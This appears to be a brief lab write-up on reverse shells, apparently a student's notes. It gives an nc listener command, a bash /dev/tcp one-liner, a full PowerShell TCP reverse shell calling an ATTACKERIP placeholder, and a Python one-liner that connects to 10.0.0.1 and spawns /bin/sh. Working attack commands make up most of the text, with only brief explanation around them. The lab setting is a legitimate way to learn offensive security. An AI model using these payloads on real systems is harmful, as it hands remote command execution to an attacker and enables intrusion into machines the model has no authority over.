This lab covered Reverse Shells implemented in many different ways.  

### nc listener and /dev/tcp bash script

This reverse shell involves setting an nc listener (`nc -nlvp {port}`) on system one, then running `/bin/bash -i >& /dev/tcp/{ip}/{port} 0>&1` from system two to open a shell from system two on system one.  

### Windows PS Reverse Shell

This reverse shell involves setting the same listener on linux system one, while running a lengthy powershell script from windows system 2: \
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535\|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 \| Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

This will open a shell from the windows system on the linux system.  

### Python3 One-liner

This reverse shell involves running the same nc listener on linux system one, then a python3 one-liner from linux system 2: \
```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

This will open a shell from the second linux system on the first.  